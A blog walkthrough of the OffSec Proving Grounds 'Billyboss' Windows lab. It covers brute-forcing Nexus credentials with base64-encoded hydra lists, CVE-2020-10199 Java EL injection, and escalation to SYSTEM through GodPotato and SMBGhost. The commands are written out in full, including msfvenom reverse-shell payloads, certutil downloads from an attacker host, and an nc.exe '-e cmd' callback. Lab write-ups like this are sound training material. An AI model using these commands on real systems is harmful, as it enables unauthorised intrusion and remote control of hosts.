---
layout: post
title: "Offsec Proving Grounds - Billyboss Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-19
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows]
img: ":2025-12-19-billyboss/Pasted-image-20251219134230.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# BillyBoss — Proving Grounds

**IP:** 192.168.236.61  
**OS:** Windows  
**Stack:** IIS 10.0, BaGet, Sonatype Nexus Repository Manager OSS 3.21.0-05  
**Vulnerability chain:** Nexus default creds → CVE-2020-10199 Java EL injection RCE → nathan shell → GodPotato (SeImpersonatePrivilege) → SYSTEM; alt: SMBGhost (CVE-2020-0796)

---

## Overview

BillyBoss is a Windows box that hides its main attack surface behind a port you might scroll past — Nexus Repository Manager sitting on 8081. The login form uses base64-encoded credentials in the POST body, which breaks standard hydra usage and forces you to prep your wordlist first. Once in, a Java EL injection vulnerability in Nexus 3.21.0 hands you a shell, and GodPotato closes the gap to SYSTEM from there.

---

## Reconnaissance

### 2.1 Port Scan

```bash
rustscan -a 192.168.236.61 -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

**Open ports:**

| Port | Service | Version |
|------|---------|---------|
| 21/tcp | FTP | Microsoft ftpd |
| 80/tcp | HTTP | IIS 10.0 (BaGet) |
| 139/445/tcp | SMB | Windows netbios |
| 8081/tcp | HTTP | Jetty 9.4.18 / Nexus OSS 3.21.0-05 |

Two web services stood out: port 80 serving a BaGet NuGet package feed, and port 8081 running Sonatype Nexus Repository Manager OSS 3.21.0-05. Nexus was the primary target — it's a known attack surface with authenticated RCE CVEs in this version range.

### 2.2 Service / Web Enumeration

Port 80 returned BaGet's JSON API index at the root — a .NET package server, no auth required. The API endpoint at `http://billyboss/v3/registration` was accessible and confirmed the hostname.

![:img](:2025-12-19-billyboss/Pasted-image-20251219135722.png)

Port 8081 loaded the Nexus Repository Manager login page.

![:img](:2025-12-19-billyboss/Pasted-image-20251219134230.png)

```bash
feroxbuster -u http://192.168.236.61:8081/ -C 403 405 503 -x php,txt,json,html -t 2 -q
```

`robots.txt` disallowed `/repository/` and `/service/` — confirming the Nexus REST API surface.

---

## Vulnerability Identification

Two attack surfaces identified:

1. **Nexus 3.21.0-05 with weak credentials** — the default admin password reset leaves a predictable credential, and the application's login endpoint accepts base64-encoded username/password pairs in the POST body. A cewl-generated wordlist encoded to base64 and brute-forced with hydra recovers valid credentials.

2. **CVE-2020-10199 — Nexus 3.21.1 and below authenticated Java EL injection** — an authenticated low-privilege user can inject Java Expression Language into a group repository membership field, achieving arbitrary OS command execution in the context of the Nexus service account.

---

## Exploitation

### Step 1: Credential Recovery — cewl + Base64 Encoding + Hydra

Nexus's login POST to `/service/rapture/session` sends credentials base64-encoded, not in plaintext. Standard hydra wordlists will not work without encoding them first.

I generated a wordlist from the Nexus page with cewl:

```bash
cewl http://192.168.236.61:8081 -w pass.txt
```

The wordlist included application-specific terms — `nexus`, `admin`, `admin123`, `billyboss` — along with their lowercase variants. I wrote a script to base64-encode both the username and password lists:

```python
import base64

def encode_base64(value):
    return base64.b64encode(value.encode('utf-8')).decode('utf-8')

for fname, outname in [('user.txt','base64_encoded_users.txt'), ('pass.txt','base64_encoded_passwords.txt')]:
    with open(fname) as f, open(outname, 'w') as o:
        for line in f:
            o.write(encode_base64(line.strip()) + '\n')
```

I confirmed the encoding manually — `nexus` encodes to `bmV4dXM=`:

```bash
echo "nexus" | base64
# bmV4dXM=
```

I ran hydra against the Nexus session endpoint using the encoded lists:

```bash
hydra -L base64_encoded_users.txt -P base64_encoded_passwords.txt \
  "http-post-form://192.168.236.61:8081/service/rapture/session:username=^USER^&password=^PASS^:S=204"
```

![:img](:2025-12-19-billyboss/Pasted-image-20251219143719.png)

![:img](:2025-12-19-billyboss/Pasted-image-20251219143826.png)

![:img](:2025-12-19-billyboss/Pasted-image-20251219143854.png)

![:img](:2025-12-19-billyboss/Pasted-image-20251219143914.png)

> **Note:** The Sonatype documentation also confirms that after a password reset, the admin account defaults to `admin123`. Trying `admin:admin123` directly is worth attempting before running hydra.

![:img](:2025-12-19-billyboss/Pasted-image-20251219134516.png)

![:img](:2025-12-19-billyboss/Pasted-image-20251219134532.png)

**Credentials recovered:**

| Username | Password |
|----------|----------|
| `nexus` | `nexus` |

I logged in to the Nexus dashboard to confirm access:

![:img](:2025-12-19-billyboss/Pasted-image-20251219144414.png)

![:img](:2025-12-19-billyboss/Pasted-image-20251219144433.png)

### Step 2: CVE-2020-10199 — Nexus Java EL Injection RCE

> Exploit reference: https://www.exploit-db.com/exploits/49385  
> CVE: CVE-2020-10199

Nexus 3.21.1 and below allow an authenticated user to create a Go group repository where the `memberNames` field is passed to a Java Expression Language evaluator without sanitisation. By injecting a Java EL expression that calls `Runtime.exec()`, arbitrary OS commands execute in the context of the Nexus service account.

The exploit runs twice — first to download the payload, then to execute it. I generated a Windows reverse shell payload with msfvenom and served it over HTTP:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.245 LPORT=8081 -f exe -o shell.exe
python3 -m http.server 80
```

I set up a listener, then ran the exploit with the download command first:

```python
# exploit.py — Run 1: download payload
CMD='cmd.exe /c certutil -urlcache -split -f http://192.168.45.245/shell.exe shell.exe'
USERNAME='nexus'
PASSWORD='nexus'
```

```bash
nc -lvnp 8081
python3 49385.py
```

```
Logging in
Logged in successfully
Command executed
```

Then ran it again to execute:

```python
# exploit.py — Run 2: execute payload
CMD='cmd.exe /c shell.exe'
```

```bash
python3 49385.py
```

```
Logging in
Logged in successfully
Command executed
```

The reverse shell connected back as `nathan`:

```
C:\Users\nathan\Nexus\nexus-3.21.0-05> whoami
billyboss\nathan
```

---

## Post-Exploitation / Local Enumeration

```powershell
whoami /priv
whoami /groups
systeminfo
type C:\Users\nathan\Desktop\local.txt
```

```
C:\Users\nathan\Desktop\local.txt
9e752e86b62d0ff4f39a3293d99eec3c
```

![:img](:2025-12-19-billyboss/Pasted-image-20251219144707.png)

I transferred and ran winpeas for automated enumeration:

```powershell
certutil -urlcache -split -f "http://192.168.45.245/win/winPEASx64.exe"
.\winPEASx64.exe
```

![:img](:2025-12-19-billyboss/Pasted-image-20251219145710.png)

![:img](:2025-12-19-billyboss/Pasted-image-20251219150203.png)

![:img](:2025-12-19-billyboss/Pasted-image-20251219150348.png)

**Key findings:**
- Running as `nathan` — service account for Nexus
- `SeImpersonatePrivilege` available — potato attack applicable
- Patch level reveals SMBGhost exposure:

```powershell
wmic qfe list
```

```
HotFixID   InstalledOn
KB4552931  5/26/2020
KB4497165  5/26/2020
KB4537759  5/26/2020
KB4552152  5/26/2020
KB4540673  5/27/2020   ← last patch, March 2020
```

The most recent KB is KB4540673 (March 2020), meaning the SMB stack has not received the patch for **CVE-2020-0796 (SMBGhost)**. Port 445 is confirmed listening. This is an alternative escalation path — see Section 6.2.

- .NET version confirmed via registry:

```powershell
Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP' -Recurse |
  Get-ItemProperty -Name version -EA 0 |
  Where { $_.PSChildName -Match '^(?!S)\p{L}'} |
  Select PSChildName, version
```

![:img](:2025-12-19-billyboss/Pasted-image-20251219151556.png)

![:img](:2025-12-19-billyboss/Pasted-image-20251219151614.png)

**.NET 4** confirmed — selected `GodPotato-NET4.exe` accordingly.

---

## Privilege Escalation

### 6.1 SYSTEM — GodPotato via SeImpersonatePrivilege (used)

GodPotato abuses the Windows COM activation infrastructure to impersonate a SYSTEM token using `SeImpersonatePrivilege`. Unlike older potato variants, it does not require a specific Windows build and works reliably across modern Windows 10/Server 2019 targets.

> Tool: https://github.com/BeichenDream/GodPotato

I transferred the binary and nc.exe to the target, then started a listener on Kali:

```bash
nc -lvnp 8081
```

```powershell
certutil -urlcache -split -f "http://192.168.45.245/GodPotato-NET4.exe"
certutil -urlcache -split -f "http://192.168.45.245/nc.exe"
```

```powershell
.\GodPotato-NET4.exe -cmd "C:\Users\nathan\Downloads\nc.exe 192.168.45.245 8081 -e cmd"
```

![:img](:2025-12-19-billyboss/Pasted-image-20251219152732.png)

```
C:\Windows\system32> whoami
nt authority\system
```

### 6.2 SYSTEM — SMBGhost (CVE-2020-0796) — Alternative Path

> CVE: CVE-2020-0796  
> Reference: https://github.com/danigargu/CVE-2020-0796

SMBGhost is a pre-auth buffer overflow in the Windows SMBv3 compression handler. Because the patch (KB4551762) was not installed on this target, the local exploit variant can be used from the `nathan` shell to corrupt a kernel token and inject shellcode into `winlogon.exe`, escalating directly to SYSTEM without requiring any privilege.

Generate shellcode and embed it in the exploit source (`exploit.cpp`, line 204):

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.245 LPORT=8081 -f csharp
```

Compile with Visual Studio (x64 Release), transfer to target, and execute:

```powershell
certutil -urlcache -split -f http://192.168.45.245/cve-2020-0796-local.exe cve-2020-0796-local.exe
.\cve-2020-0796-local.exe
```

```
-= CVE-2020-0796 LPE =-
Found kernel token at 0xffffab002ca2c060
Sending compressed buffer...
SEP_TOKEN_PRIVILEGES changed
Injecting shellcode in winlogon...
Success! ;)
```

```
C:\Windows\system32> whoami
nt authority\system
```

---

## Proof

```powershell
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt; ipconfig
```

```
afb35ebe1b38cbf57716b7f1f21df962
```

![:img](:2025-12-19-billyboss/Pasted-image-20251219152453.png)

---

## What I Learned

**What worked:** Pre-encoding the wordlist to base64 before running hydra. Nexus sends credentials as base64-encoded POST body parameters — a standard plaintext wordlist would fail completely without this step. The cewl-generated list was also useful because it pulled application-specific terms (`nexus`, `billyboss`) that aren't in generic wordlists.

**What I got stuck on:** The exploit runs twice — once to download the payload via certutil, once to execute it. If you treat it as a single-shot exploit and only run it once, you get `Command executed` with no shell and no indication of what went wrong.

**Key takeaway:** Always check vendor documentation for default credentials before building custom wordlists. Sonatype documents that `admin:admin123` is the post-reset default — trying that first would have saved the entire cewl/base64 encoding step.

---

## References

- CVE-2020-10199 — Sonatype Nexus Repository Manager RCE
- EDB-49385 — https://www.exploit-db.com/exploits/49385
- GodPotato — https://github.com/BeichenDream/GodPotato
- Sonatype Nexus password reset — https://help.sonatype.com/en/reset-the-admin-password.html
- CVE-2020-0796 (SMBGhost) — https://github.com/danigargu/CVE-2020-0796
- CWE-917: Improper Neutralisation of Special Elements used in an Expression Language Statement
